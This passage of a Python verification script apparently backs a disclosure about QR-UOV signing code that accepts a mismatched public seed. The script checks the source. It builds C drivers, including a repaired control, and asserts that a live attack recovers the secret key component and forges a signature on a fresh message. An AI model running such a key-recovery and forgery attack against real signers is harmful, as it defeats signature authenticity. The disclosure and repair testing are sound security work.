        pinned[f"QR-UOV/{PACKAGE}/{rel}"] = digest

    result: dict = {
        "candidate": CANDIDATE,
        "evidence": EVIDENCE,
        "source_sha256": pinned,
        "checks": {},
        "measurements": {},
        "status": "FAIL",
    }
    checks, meas = result["checks"], result["measurements"]

    # 1. Verify pinned SHA-256 digests
    found = {}
    for key in pinned:
        p = HERE.parent / key
        found[key] = sha256(p) if p.is_file() else "missing"
    checks["source_hashes_match_pins"] = found == pinned
    if not checks["source_hashes_match_pins"]:
        meas["hash_mismatches"] = sorted(k for k in pinned if found[k] != pinned[k])
        return emit(result, args.output)

    # 2. Source & specification inspection
    qruov_h = (REF / "qruov.h").read_text(encoding="ascii")
    sign_c = (REF / "sign.c").read_text(encoding="ascii")
    common_c = (REF / "qruov_common.c").read_text(encoding="ascii")
    ref_c = (REF / "qruov.c").read_text(encoding="ascii")
    opt_c = (OPT / "qruov.c").read_text(encoding="ascii")
    avx2_c = (AVX2 / "qruov.c").read_text(encoding="ascii")

    qruov_sign_decl = (
        "int qruov_sign(const SEED_PK seed_pk, const SEED_SK seed_sk, "
        "const SEED_SK seed_y, const SEED_SK seed_r, const SEED_SK seed_sol, "
        "const uint8_t msg[], size_t msg_len, SALT sig_r, SIG_S sig_s);"
    )
    fn_common_sign = common_c.partition("int qruov_common_sign_scalar(")[2]
    fn_ref_sign = ref_c.partition("int qruov_sign(")[2].partition("int qruov_verify(")[0]
    fn_opt_sign = opt_c.partition("int qruov_sign(")[2].partition("int qruov_verify(")[0]
    fn_avx2_sign = avx2_c.partition("int qruov_sign(")[2].partition("int qruov_verify(")[0]
    fn_crypto_sign = sign_c.partition("int crypto_sign(")[2].partition("int crypto_sign_open(")[0]

    checks["exported_qruov_sign_decl_identical_across_all_3_trees"] = (
        qruov_sign_decl in qruov_h
        and sha256(REF / "qruov.h") == sha256(OPT / "qruov.h") == sha256(AVX2 / "qruov.h")
    )
    checks["qruov_sign_lacks_seed_pk_validation_across_ref_opt_avx2"] = (
        "prepare_seed_pk_from_seed" not in fn_common_sign
        and "prepare_seed_pk_from_seed" not in fn_ref_sign
        and "prepare_seed_pk_from_seed" not in fn_opt_sign
        and "prepare_seed_pk_from_seed" not in fn_avx2_sign
        and "sign_build_system(eqn, u, sdt, y, seed_pk);" in fn_common_sign
        and "sign_build_system(eqn, u, sd, y, seed_pk);" in fn_avx2_sign
    )
    checks["control_crypto_sign_derives_seed_pk_internally_across_all_3_trees"] = (
        "prepare_seed_pk_from_seed(seed_pk, seed_sk);" in fn_crypto_sign
        and "qruov_sign(seed_pk, seed_sk, seed_y, seed_r, seed_sol, m, mlen, sig_r, sig_s)" in fn_crypto_sign
        and sha256(REF / "sign.c") == sha256(OPT / "sign.c") == sha256(AVX2 / "sign.c")
    )

    param_table = compute_param_table()
    meas["parameter_query_table"] = param_table
    checks["param_table_1q127L3_matches_exact_dimensions"] = (
        param_table["1q127L3"]["p3_eq_coeffs_D"] == 513
        and param_table["1q127L3"]["quad_monomials_Dq"] == 1378
        and param_table["1q127L3"]["K_total_seed_pks"] == 27
        and param_table["1q127L3"]["wrong_seed_pks"] == 26
        and param_table["1q127L3"]["left_kernel_dim"] == 80
        and param_table["1q127L3"]["min_wrong_seed_pk_queries"] == 13338
    )

    # 3. Check required tools
    gcc = shutil.which("gcc")
    pdftotext = shutil.which("pdftotext")
    if gcc is None or pdftotext is None:
        result["status"] = "SKIP"
        meas["skip_reason"] = "gcc or pdftotext not found"
        return emit(result, args.output)

    pdf_pages = subprocess.check_output(
        [pdftotext, "-layout", str(SPEC), "-"], timeout=60
    ).decode("utf-8", "replace").split("\f")
    spec_hits = {
        name: squash(quote) in squash(pdf_pages[page - 1])
        for name, (page, quote) in SPEC_QUOTES.items()
    }
    checks["control_spec_alg2_derives_seed_pk_from_seed_sk"] = all(spec_hits.values())
    meas["spec_quotes"] = {
        name: {"page": page, "found": spec_hits[name]}
        for name, (page, _) in SPEC_QUOTES.items()
    }

    # 4. Build and run C witnesses strictly inside a TemporaryDirectory
    with tempfile.TemporaryDirectory(prefix="qruov-10-") as td:
        work = Path(td)
        probe = work / "probe.c"
        probe.write_text(PROBE_C, encoding="ascii")
        if subprocess.run([gcc, str(probe), "-lcrypto", "-o", str(work / "probe")],
                          capture_output=True, timeout=60).returncode != 0:
            result["status"] = "SKIP"
            meas["skip_reason"] = "OpenSSL development headers/libcrypto unavailable"
            return emit(result, args.output)

        # Detect AVX2 + BMI2 + AES-NI runtime support cleanly
        has_avx2 = False
        if platform.machine() in ("x86_64", "AMD64"):
            avx_probe = work / "avx_probe.c"
            avx_probe.write_text(AVX2_PROBE_C, encoding="ascii")
            avx_bin = work / "avx_probe"
            if subprocess.run(
                [gcc, "-O2", "-mavx2", "-mbmi2", "-maes", str(avx_probe), "-o", str(avx_bin)],
                capture_output=True, timeout=60,
            ).returncode == 0:
                if subprocess.run([str(avx_bin)], capture_output=True, timeout=10).returncode == 0:
                    has_avx2 = True

        parity_drv = work / "parity_driver.c"
        parity_drv.write_text(PARITY_DRIVER_C, encoding="ascii")
        attack_drv = work / "attack_driver.c"
        attack_drv.write_text(ATTACK_DRIVER_C, encoding="ascii")

        # Create repaired temporary copies of ref/opt/(avx2) qruov.c
        rep_ref_dir = work / "rep_ref"
        rep_ref_dir.mkdir()
        patch_qruov_c_with_guard(REF / "qruov.c", rep_ref_dir / "qruov.c")

        rep_opt_dir = work / "rep_opt"
        rep_opt_dir.mkdir()
        patch_qruov_c_with_guard(OPT / "qruov.c", rep_opt_dir / "qruov.c")

        rep_avx2_dir = work / "rep_avx2"
        if has_avx2:
            rep_avx2_dir.mkdir()
            patch_qruov_c_with_guard(AVX2 / "qruov.c", rep_avx2_dir / "qruov.c")

        common_flags = ["-O3", "-D_DEFAULT_SOURCE", "-DPRG_IS_AES=0", "-DQRUOV_PARAM_1q127L3"]
        avx2_flags = ["-mavx2", "-mbmi2", "-maes", "-DPRIM_AES_BACKEND_X86AESNI=1"]

        # Compile each tree's shared .c units once in parallel, then link all binaries.
        obj_dir = work / "obj"
        obj_dir.mkdir()
        obj_jobs: list[tuple[str, list[str]]] = []

        def queue_tree_objs(
            tag: str, src_dir: Path, srcs: tuple[str, ...], extra: list[str], rep_qruov: Path
        ) -> tuple[list[Path], Path, Path]:
            shared_objs: list[Path] = []
            unmod_qruov_o = obj_dir / f"{tag}_qruov_unmod.o"
            rep_qruov_o = obj_dir / f"{tag}_qruov_rep.o"
            for s in srcs:
                if s == "qruov.c":
                    obj_jobs.append((
                        f"{tag}:qruov.c",
                        [gcc, "-c", *common_flags, *extra, "-I", str(src_dir),
                         str(src_dir / s), "-o", str(unmod_qruov_o)],
                    ))
                    obj_jobs.append((
                        f"{tag}:qruov_rep.c",
                        [gcc, "-c", *common_flags, *extra, "-I", str(src_dir),
                         str(rep_qruov), "-o", str(rep_qruov_o)],
                    ))
                else:
                    o = obj_dir / f"{tag}_{Path(s).stem}.o"
                    shared_objs.append(o)
                    obj_jobs.append((
                        f"{tag}:{s}",
                        [gcc, "-c", *common_flags, *extra, "-I", str(src_dir),
                         str(src_dir / s), "-o", str(o)],
                    ))
            return shared_objs, unmod_qruov_o, rep_qruov_o

        ref_shared, ref_q_unmod, ref_q_rep = queue_tree_objs(
            "ref", REF, REF_SRCS, [], rep_ref_dir / "qruov.c"
        )
        opt_shared, opt_q_unmod, opt_q_rep = queue_tree_objs(
            "opt", OPT, OPT_SRCS, [], rep_opt_dir / "qruov.c"
        )
        avx2_shared: list[Path] = []
        avx2_q_unmod = avx2_q_rep = Path()
        if has_avx2:
            avx2_shared, avx2_q_unmod, avx2_q_rep = queue_tree_objs(
                "avx2", AVX2, AVX2_SRCS, avx2_flags, rep_avx2_dir / "qruov.c"
            )

        # Driver objects (parity uses ref headers; identical ABI across ref/opt/avx2)
        parity_ref_o = obj_dir / "parity_ref_drv.o"
        parity_opt_o = obj_dir / "parity_opt_drv.o"
        obj_jobs.append((
            "drv:parity_ref",
            [gcc, "-c", *common_flags, "-I", str(REF), str(parity_drv), "-o", str(parity_ref_o)],
        ))
        obj_jobs.append((
            "drv:parity_opt",
            [gcc, "-c", *common_flags, "-I", str(OPT), str(parity_drv), "-o", str(parity_opt_o)],
        ))
        parity_avx2_o = obj_dir / "parity_avx2_drv.o"
        if has_avx2:
            obj_jobs.append((
                "drv:parity_avx2",
                [gcc, "-c", *common_flags, *avx2_flags, "-I", str(AVX2),
                 str(parity_drv), "-o", str(parity_avx2_o)],
            ))

        attack_tree = "Optimized_Implementation/avx2" if has_avx2 else "Reference_Implementation/ref"
        attack_drv_o = obj_dir / "attack_drv.o"
        if has_avx2:
            obj_jobs.append((
                "drv:attack_avx2",
                [gcc, "-c", *common_flags, *avx2_flags, "-I", str(AVX2),
                 str(attack_drv), "-o", str(attack_drv_o)],
            ))
        else:
            obj_jobs.append((
                "drv:attack_ref",
                [gcc, "-c", *common_flags, "-I", str(REF),
                 str(attack_drv), "-o", str(attack_drv_o)],
            ))

        parity_bins: dict[str, Path] = {
            "ref": work / "parity_ref",
            "opt": work / "parity_opt",
        }
        repair_bins: dict[str, Path] = {
            "ref": work / "repair_ref",
            "opt": work / "repair_opt",
        }
        if has_avx2:
            parity_bins["avx2"] = work / "parity_avx2"
            repair_bins["avx2"] = work / "repair_avx2"
        attack_bin = work / "attack_1q127L3_shake"

        link_jobs: list[tuple[str, list[str]]] = [
            ("link:parity_ref",
             [gcc, *[str(o) for o in ref_shared], str(ref_q_unmod), str(parity_ref_o),
              "-lcrypto", "-o", str(parity_bins["ref"])]),
            ("link:parity_opt",
             [gcc, *[str(o) for o in opt_shared], str(opt_q_unmod), str(parity_opt_o),
              "-lcrypto", "-o", str(parity_bins["opt"])]),
            ("link:repair_ref",
             [gcc, *[str(o) for o in ref_shared], str(ref_q_rep), str(parity_ref_o),
              "-lcrypto", "-o", str(repair_bins["ref"])]),
            ("link:repair_opt",
             [gcc, *[str(o) for o in opt_shared], str(opt_q_rep), str(parity_opt_o),
              "-lcrypto", "-o", str(repair_bins["opt"])]),
        ]
        if has_avx2:
            link_jobs.extend([
                ("link:parity_avx2",
                 [gcc, *[str(o) for o in avx2_shared], str(avx2_q_unmod), str(parity_avx2_o),
                  "-lpthread", "-lcrypto", "-o", str(parity_bins["avx2"])]),
                ("link:repair_avx2",
                 [gcc, *[str(o) for o in avx2_shared], str(avx2_q_rep), str(parity_avx2_o),
                  "-lpthread", "-lcrypto", "-o", str(repair_bins["avx2"])]),
                ("link:attack_avx2",
                 [gcc, *[str(o) for o in avx2_shared], str(avx2_q_unmod), str(attack_drv_o),
                  "-lpthread", "-lcrypto", "-o", str(attack_bin)]),
            ])
        else:
            link_jobs.append((
                "link:attack_ref",
                [gcc, *[str(o) for o in ref_shared], str(ref_q_unmod), str(attack_drv_o),
                 "-lpthread", "-lcrypto", "-o", str(attack_bin)],
            ))

        def run_cc(job: tuple[str, list[str]]) -> None:
            tag, cmd = job
            res = subprocess.run(cmd, capture_output=True, text=True, timeout=120)
            if res.returncode != 0:
                raise RuntimeError(f"{tag} failed: {res.stderr[-1200:]}")

        t_build0 = time.monotonic()
        try:
            workers = min(16, max(1, os.cpu_count() or 4))
            with ThreadPoolExecutor(max_workers=workers) as pool:
                list(pool.map(run_cc, obj_jobs))
                list(pool.map(run_cc, link_jobs))
        except (RuntimeError, subprocess.TimeoutExpired) as err:
            checks["live_c_builds_succeeded"] = False
            meas["build_error"] = str(err)
            return emit(result, args.output)
        t_build1 = time.monotonic()
        checks["live_c_builds_succeeded"] = True

        # 4a. Run cross-tree parity check on unmodified ref, opt, (and avx2)
        parity_res: dict[str, dict[str, str]] = {}
        for tree_tag, bpath in parity_bins.items():
            out = subprocess.check_output([str(bpath)], text=True, timeout=60)
            parity_res[tree_tag] = parse_kv_line(out)

        checks["cross_tree_mismatched_seed_pk_accepted_and_byte_identical"] = (
            all(
                r["honest_api_ok"] == "1"
                and r["rc_hon"] == "0"
                and r["rc_mis"] == "0"
                and r["v_alt"] == "1"
                and r["v_real"] == "0"
                for r in parity_res.values()
            )
            and len({(r["mis_r"], r["mis_s"]) for r in parity_res.values()}) == 1
            and len({(r["hon_r"], r["hon_s"]) for r in parity_res.values()}) == 1
        )

        # 4b. Run repaired qruov_sign validation control
        repair_res: dict[str, dict[str, str]] = {}
        for tree_tag, bpath in repair_bins.items():
            out = subprocess.check_output([str(bpath), "control_repair"], text=True, timeout=60)
            repair_res[tree_tag] = parse_kv_line(out)

        checks["control_repaired_qruov_sign_keeps_honest_identical_and_rejects_all_mismatches"] = (
            all(
                r["rc_hon"] == "0"
                and r["rejected"] == "26"
                and r["accepted"] == "0"
                and r["hon_r"] == parity_res[tree_tag]["hon_r"]
                and r["hon_s"] == parity_res[tree_tag]["hon_s"]
                for tree_tag, r in repair_res.items()
            )
        )

        # 4c. Run full live end-to-end S' recovery + fresh-message forgery
        nthreads = min(16, max(1, os.cpu_count() or 4))
        attack_out = subprocess.check_output(
            [str(attack_bin), str(nthreads)], text=True, timeout=300
        )
        atk = json.loads(attack_out)

    checks["live_1q127L3_fresh_randomness_zero_reuse_across_14040_calls"] = (
        atk["honest_api_ok"] is True
        and atk["total_qruov_sign_calls"] == 14040
        and atk["duplicate_seed_y"] == 0
        and atk["duplicate_seed_r"] == 0
        and atk["duplicate_seed_sol"] == 0
        and atk["duplicate_salts"] == 0
    )
    checks["live_1q127L3_all_26_alternate_p3_recovered_bit_exact"] = (
        atk["p3_full_rank_count"] == 26
        and atk["p3_total_resid_errs"] == 0
        and atk["p3_eval_exact_matches"] == atk["p3_eval_total_coeffs"] == 26 * 54 * 513
    )
    checks["live_1q127L3_left_kernel_exact_over_F_127_cube"] = (
        atk["mquad_rows"] == 1458
        and atk["mquad_cols"] == 1378
        and atk["mquad_rank"] == 1378
        and atk["left_kernel_dim"] == 80
        and atk["fql3_inv_ok"] is True
        and atk["kernel_check_errs"] == 0
    )
    checks["live_1q127L3_full_S_prime_recovered_100_percent"] = (
        atk["col_full_rank_count"] == 18
        and atk["col_total"] == 18
        and atk["col_resid_errs"] == 0
        and atk["sd_exact_matches"] == atk["sd_total_bytes"] == 2808
    )
    checks["live_1q127L3_fresh_message_forgery_accepted_by_unmodified_crypto_sign_open"] = (
        atk["forge_sign_rc"] == 0
        and atk["forge_open_rc"] == 0
        and atk["forge_msg_matches"] is True
        and atk["corrupted_sd_open_rc"] != 0
    )

    meas.update({
        "avx2_host_detected": has_avx2,
        "attack_unmodified_tree": attack_tree,
        "cross_tree_parity": {
            t: {
                "honest_api_ok": r["honest_api_ok"] == "1",
                "rc_hon": int(r["rc_hon"]),
                "rc_mis": int(r["rc_mis"]),
                "verifies_under_alt_p3": r["v_alt"] == "1",
                "verifies_under_real_pk": r["v_real"] == "1",
                "mis_sig_sha256_prefix": hashlib.sha256(
                    bytes.fromhex(r["mis_r"] + r["mis_s"])
                ).hexdigest()[:16],
            }
            for t, r in parity_res.items()
        },
        "control_repaired_qruov_sign": {
            t: {
                "honest_rc": int(r["rc_hon"]),
                "honest_sig_byte_identical": (
                    r["hon_r"] == parity_res[t]["hon_r"]
                    and r["hon_s"] == parity_res[t]["hon_s"]
                ),
                "mismatched_rejected": int(r["rejected"]),
                "mismatched_accepted": int(r["accepted"]),
            }
            for t, r in repair_res.items()
        },
        "live_attack_1q127L3_shake": atk,
        "timing_sec": {
            "compile_sec": round(t_build1 - t_build0, 3),
            "total_script_sec": round(time.monotonic() - t0, 3),
        },
    })

    result["status"] = "PASS" if all(checks.values()) else "FAIL"
    return emit(result, args.output)


if __name__ == "__main__":
    raise SystemExit(main())
